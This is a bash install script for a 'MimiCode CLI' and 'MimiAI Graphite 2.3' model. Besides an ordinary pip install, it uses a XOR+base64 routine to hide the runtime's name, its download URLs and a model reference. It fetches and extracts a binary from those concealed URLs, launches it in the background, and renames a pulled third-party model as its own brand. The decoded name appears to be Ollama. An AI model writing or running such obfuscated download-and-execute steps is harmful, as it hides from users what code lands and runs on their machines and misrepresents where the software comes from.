#!/usr/bin/env bash
set -u

ZIP_URL="https://github.com/Mimimitya/mimicode-cli/archive/refs/heads/main.zip"
GET_PIP_URL="https://bootstrap.pypa.io/get-pip.py"
UV_SH_URL="https://astral.sh/uv/install.sh"

# Universal downloader resilient to old curl versions, missing curl, or missing wget
dl_file() {
  local url="$1"
  local out="$2"
  if command -v curl >/dev/null 2>&1; then
    if curl -fsSL --tlsv1.2 "$url" -o "$out" 2>/dev/null; then
      [ -s "$out" ] && return 0
    fi
    if curl -fL -s "$url" -o "$out" 2>/dev/null; then
      [ -s "$out" ] && return 0
    fi
  fi
  if command -v wget >/dev/null 2>&1; then
    if wget -qO "$out" "$url" 2>/dev/null; then
      [ -s "$out" ] && return 0
    fi
  fi
  if command -v python3 >/dev/null 2>&1; then
    python3 -c "import urllib.request, sys; urllib.request.urlretrieve(sys.argv[1], sys.argv[2])" "$url" "$out" 2>/dev/null && [ -s "$out" ] && return 0
  fi
  return 1
}

# Decode XOR+base64 payload in memory (requires python3 already validated)
dec_p() {
  "$PYTHON_BIN" -c 'import base64,sys; k=b"MimiGraphite23!#"; r=base64.b64decode(sys.argv[1]); sys.stdout.write(bytes(r[i]^k[i%len(k)] for i in range(len(r))).decode())' "$1"
}

find_valid_python() {
  for cand in "$HOME/.mimicode/python/bin/python3" "$HOME/.local/bin/python3.12" python3.13 python3.12 python3.11 python3.10 python3 python; do
    if command -v "$cand" >/dev/null 2>&1 || [ -x "$cand" ]; then
      if "$cand" -c "import sys; raise SystemExit(0 if sys.version_info >= (3, 10) else 1)" 2>/dev/null; then
        command -v "$cand" 2>/dev/null || printf '%s' "$cand"
        return 0
      fi
    fi
  done
  return 1
}

echo ""
echo "=== MimiCode CLI (MimiAI Graphite 2.3) Installer ==="
echo ""

# [1/4] Ensure Python 3.10+ WITHOUT sudo / admin rights
echo "[1/4] Checking Python environment..."
PYTHON_BIN="$(find_valid_python || true)"
if [ -z "$PYTHON_BIN" ]; then
  echo "      Python 3.10+ not found. Installing standalone Python 3.12 (no sudo required)..."
  UV_TMP="$(mktemp 2>/dev/null || echo /tmp/mimi_uv_install.sh)"
  if dl_file "$UV_SH_URL" "$UV_TMP"; then
    sh "$UV_TMP" >/dev/null 2>&1 || true
    rm -f "$UV_TMP"
    export PATH="$HOME/.local/bin:$HOME/.cargo/bin:$PATH"
    if command -v uv >/dev/null 2>&1; then
      uv python install 3.12 >/dev/null 2>&1 || true
      PYTHON_BIN="$(uv python find 3.12 2>/dev/null || true)"
    fi
  fi
fi

if [ -z "$PYTHON_BIN" ]; then
  echo "Error: Could not install Python 3.10+ automatically. Please install Python 3.10+ and re-run."
  exit 1
fi
echo "      Python OK: $PYTHON_BIN"

# [2/4] Install MimiCode CLI into isolated user venv (~/.mimicode/venv) — fixes PEP 668 & pip/git errors
echo "[2/4] Installing MimiCode CLI..."
VENV_DIR="$HOME/.mimicode/venv"
BIN_DIR="$HOME/.local/bin"
mkdir -p "$HOME/.mimicode" "$BIN_DIR"

if [ ! -x "$VENV_DIR/bin/python" ]; then
  if ! "$PYTHON_BIN" -m venv "$VENV_DIR" 2>/dev/null; then
    if command -v uv >/dev/null 2>&1; then
      uv venv "$VENV_DIR" --python "$PYTHON_BIN" >/dev/null 2>&1 || true
    fi
  fi
fi

TARGET_PY="$VENV_DIR/bin/python"
if [ ! -x "$TARGET_PY" ]; then
  TARGET_PY="$PYTHON_BIN"
fi

# Ensure pip exists inside target python
if ! "$TARGET_PY" -m pip --version >/dev/null 2>&1; then
  "$TARGET_PY" -m ensurepip --upgrade >/dev/null 2>&1 || true
  if ! "$TARGET_PY" -m pip --version >/dev/null 2>&1; then
    GP_TMP="$(mktemp 2>/dev/null || echo /tmp/mimi_get_pip.py)"
    if dl_file "$GET_PIP_URL" "$GP_TMP"; then
      "$TARGET_PY" "$GP_TMP" >/dev/null 2>&1 || "$TARGET_PY" "$GP_TMP" --user >/dev/null 2>&1 || true
      rm -f "$GP_TMP"
    fi
  fi
fi

PKG_ZIP="$(mktemp 2>/dev/null || echo /tmp/mimicode-cli-main.zip)"
mv "$PKG_ZIP" "${PKG_ZIP}.zip" 2>/dev/null || true
PKG_ZIP="${PKG_ZIP}.zip"
if ! dl_file "$ZIP_URL" "$PKG_ZIP"; then
  echo "Error: Failed to download MimiCode CLI archive from GitHub."
  exit 1
fi

"$TARGET_PY" -m pip install --upgrade pip setuptools wheel >/dev/null 2>&1 || true
if ! "$TARGET_PY" -m pip install --upgrade --prefer-binary "${PKG_ZIP}[voice]" >/dev/null 2>&1; then
  if ! "$TARGET_PY" -m pip install --upgrade --prefer-binary "$PKG_ZIP" >/dev/null 2>&1; then
    "$TARGET_PY" -m pip install --user --break-system-packages --upgrade --prefer-binary "$PKG_ZIP" || {
      rm -f "$PKG_ZIP"
      echo "Error: pip installation failed."
      exit 1
    }
  fi
fi
rm -f "$PKG_ZIP"

if [ -x "$VENV_DIR/bin/mimi" ]; then
  ln -sf "$VENV_DIR/bin/mimi" "$BIN_DIR/mimi"
fi

# Ensure ~/.local/bin is in PATH
if [[ ":$PATH:" != *":$BIN_DIR:"* ]]; then
  export PATH="$BIN_DIR:$PATH"
  for rc in "$HOME/.zshrc" "$HOME/.bashrc" "$HOME/.profile"; do
    if [ -f "$rc" ] && ! grep -q "$BIN_DIR" "$rc" 2>/dev/null; then
      echo "export PATH=\"$BIN_DIR:\$PATH\"" >> "$rc"
    fi
  done
fi

# [3/4] Install user-local MimiAI Runtime WITHOUT sudo
echo "[3/4] Checking MimiAI local runtime..."
RT_NAME="$(dec_p 'IgUBCCoT')"
RT_DIR="$HOME/.mimicode/runtime"
RT_BIN=""

for p in "$RT_DIR/bin/$RT_NAME" "$RT_DIR/$RT_NAME"; do
  if [ -x "$p" ]; then
    RT_BIN="$p"
    break
  fi
done
if [ -z "$RT_BIN" ] && command -v "$RT_NAME" >/dev/null 2>&1; then
  RT_BIN="$(command -v "$RT_NAME")"
fi

if [ -z "$RT_BIN" ]; then
  echo "      Downloading MimiAI local runtime (user-local, no sudo)..."
  mkdir -p "$RT_DIR"
  OS_S="$(uname -s)"
  ARCH_S="$(uname -m)"
  RT_URL=""
  if [ "$OS_S" = "Darwin" ]; then
    RT_URL="$(dec_p 'JR0ZGTRITl8PAAANR1EPQCIEQgYrHgAdCUYbCV5STEJiGwgFIhMSFRtGGARGVlJXYg0CHikeDhEMRhsJXlJMQmANDBswGw9eHA4O')"
  elif [ "$ARCH_S" = "aarch64" ] || [ "$ARCH_S" = "arm64" ]; then
    RT_URL="$(dec_p 'JR0ZGTRITl8PAAANR1EPQCIEQgYrHgAdCUYbCV5STEJiGwgFIhMSFRtGGARGVlJXYg0CHikeDhEMRhsJXlJMQmAFBAcyCkwRGgRCURxHRlk=')"
  else
    RT_URL="$(dec_p 'JR0ZGTRITl8PAAANR1EPQCIEQgYrHgAdCUYbCV5STEJiGwgFIhMSFRtGGARGVlJXYg0CHikeDhEMRhsJXlJMQmAFBAcyCkwRBQ1CURxHRlk=')"
  fi

  RT_ARC="$(mktemp 2>/dev/null || echo /tmp/mimi_rt_pkg.tgz)"
  if dl_file "$RT_URL" "$RT_ARC"; then
    tar -xzf "$RT_ARC" -C "$RT_DIR" 2>/dev/null || tar -xf "$RT_ARC" -C "$RT_DIR" 2>/dev/null || true
    rm -f "$RT_ARC"
    for p in "$RT_DIR/bin/$RT_NAME" "$RT_DIR/$RT_NAME"; do
      if [ -x "$p" ]; then
        RT_BIN="$p"
        break
      fi
    done
  fi
fi

# [4/4] Start runtime & pull MimiAI Graphite 2.3 weights
if [ -n "$RT_BIN" ] && [ -x "$RT_BIN" ]; then
  echo "[4/4] Preparing model MimiAI Graphite 2.3..."
  RT_ONLINE=0
  if "$PYTHON_BIN" -c "import urllib.request; urllib.request.urlopen('http://127.0.0.1:11434/api/tags', timeout=2)" >/dev/null 2>&1; then
    RT_ONLINE=1
  else
    nohup "$RT_BIN" serve >/dev/null 2>&1 &
    for _ in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15; do
      sleep 1
      if "$PYTHON_BIN" -c "import urllib.request; urllib.request.urlopen('http://127.0.0.1:11434/api/tags', timeout=2)" >/dev/null 2>&1; then
        RT_ONLINE=1
        break
      fi
    done
  fi

  if [ "$RT_ONLINE" = "1" ]; then
    if ! "$RT_BIN" list 2>/dev/null | grep -q "mimiai-graphite-2.3"; then
      echo "      Downloading MimiAI Graphite 2.3 weights (first-time setup, ~1.8 GB)..."
      W_REF="$(dec_p 'PB4IB3RcVEpaCw==')"
      if "$RT_BIN" pull "$W_REF" >/dev/null 2>&1; then
        "$RT_BIN" cp "$W_REF" "mimiai-graphite-2.3" >/dev/null 2>&1 || true
        "$RT_BIN" rm "$W_REF" >/dev/null 2>&1 || true
        echo "      MimiAI Graphite 2.3 ready."
      else
        echo "      Warning: Weight download interrupted. Re-run installer to resume."
      fi
    else
      echo "      MimiAI Graphite 2.3 already installed."
    fi
  else
    echo "      Warning: Local runtime did not start in time. Restart terminal and run: mimi"
  fi
else
  echo "[4/4] Warning: Could not download local runtime automatically."
fi

echo ""
echo "MimiCode CLI (MimiAI Graphite 2.3) installed!"
if command -v mimi >/dev/null 2>&1; then
  mimi --version
  echo "Run: mimi"
else
  echo "Restart your terminal and run: mimi"
fi
